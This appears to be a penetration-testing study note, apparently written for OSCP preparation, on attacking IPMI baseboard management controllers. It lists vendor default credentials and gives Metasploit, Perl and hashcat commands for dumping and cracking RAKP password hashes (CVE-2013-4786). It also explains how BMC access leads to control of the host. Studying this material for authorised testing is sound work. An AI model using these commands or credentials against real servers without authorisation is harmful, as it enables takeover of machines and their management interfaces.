# IPMI Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Default credentials | BMC exposed | web/SSH/Telnet access |
| 2 | RAKP hash dump → crack | IPMI 2.0 | BMC password |
| 3 | BMC access → host access | BMC admin | console, virtual media, reboot |

## 1. Default credentials

| Product | Credentials |
| --- | --- |
| Dell iDRAC | `root:calvin` |
| HP iLO | `Administrator:<8 random chars with numbers and uppercase>` |
| Supermicro IPMI | `ADMIN:ADMIN` |

> Try the same credentials over SSH or Telnet: many BMCs expose them there too.

## 2. RAKP hash dump → crack

IPMI 2.0 RAKP sends the password hash **before** authentication (CVE-2013-4786).

```shell
msfconsole -q -x "use auxiliary/scanner/ipmi/ipmi_dumphashes; set RHOSTS <ip>; run"
```

```shell
perl rak-the-ripper.pl <ip>                # alternative dumper
hashcat -m 7300 ipmi.txt -a 3 ?1?1?1?1?1?1?1?1 -1 ?d?u
```

> Full tool note: [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/623-UDP IPMI/rak-the-ripper.pl|rak-the-ripper.pl]].

## 3. BMC access → host access

With BMC admin you can open a remote console, mount virtual media, or reboot the host. That is often enough to get root/SYSTEM on the machine behind it.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/623-UDP IPMI/IPMI|IPMI]] — main note
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/623-UDP IPMI/rak-the-ripper.pl|rak-the-ripper.pl]]
